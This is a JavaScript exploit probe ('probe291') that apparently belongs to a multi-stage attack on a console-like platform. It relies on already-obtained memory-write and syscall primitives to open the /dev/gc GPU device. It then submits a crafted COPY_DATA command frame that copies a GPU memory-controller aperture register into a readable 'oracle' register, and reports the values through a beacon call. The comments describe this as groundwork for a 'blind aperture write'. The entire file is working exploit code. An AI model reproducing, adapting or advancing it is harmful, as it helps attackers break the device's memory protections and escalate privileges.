// probe291 — config-register READBACK via frame-open COPY_DATA.
// Copies GCMC_VM_SYSTEM_APERTURE_LOW_ADDR (0x2985) into 0x226e, then reads it
// with the existing 0x40108129 oracle. Proves we can READ GMC config registers,
// de-risking the blind aperture write.
// R0: open("/dev/gc")
// R1: [0x40108129 read orig TF regs] [0xc0488131 frame COPY_DATA 0x2985 -> 0x226e]
// R2: 0x40108129 read back  -> if 0x226e changed, readback works
// R3: 0x80048128 restore original TF regs
globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;
const READ = 0x40108129, WRITE = 0x80048128, FRAME = 0xc0488131;
let P = 0, R1 = 0, R2 = 0, W = 0, F = 0, fd = -1;
let oA = 0, oS = 0, nA = 0, nS = 0, r0 = 0, r1 = 0, r2 = 0, e0 = 0;
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  R1 = malloc(16); R2 = malloc(16); W = malloc(16); F = malloc(72);
  for (let i = 0; i < 72; i++) write8(F + i, 0);
  // IB1 (idx0..3): NOP,NOP,NOP(1)[forced]
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  // idx4 NOP; idx5..10 COPY_DATA (src 0x2985 -> dst 0x226e)
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); // header COPY_DATA: 6 dwords -> n=4
  write32(F + 0x0c, 0x00000000); // control: src=reg, dst=reg, 32-bit
  write32(F + 0x10, 0x00002985); // src reg = APERTURE_LOW_ADDR
  write32(F + 0x14, 0x00000000); // src hi
  write32(F + 0x18, 0x0000226e); // dst reg = oracle 0x226e
  write32(F + 0x1c, 0x00000000); // dst hi (forced)
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function u32(a) { const b = native_context.stage.backing; return stage_view.getUint32(a - b, true) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, R1], tag: 'read0' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'frame' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 2) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, READ, R2], tag: 'readF' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  write64(W, oA); write32(W + 8, oS); write32(W + 0xc, 0);
  return [{ rax: 54, address: t.syscall_wrapper, args: [fd, WRITE, W], tag: 'restore' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { oA = u64(R1); oS = u32(R1 + 8); r0 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); r1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); }
  if (R === 2) { nA = u64(R2); nS = u32(R2 + 8); r2 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); try { e0 = read_uint32(read_memory(Number(BigInt.asIntN(64, v[2])), 4, 'e'), 0); } catch (x) { e0 = -3; } }
  return R + 1 >= 4;
}
function poc_finish() {
  const h = (v) => '0x' + v.toString(16);
  const apLow = (nA >> 8n) & 0xffffffffn;
  beacon('P291', `fd=${fd}|orig=${h(oA)}/${h(BigInt(oS))}` +
    `|read0=${r0}|frame=${r1}|after=${h(nA)}/${h(BigInt(nS))}|apLow=${h(apLow)}|readF=${r2}/e${e0}`);
}
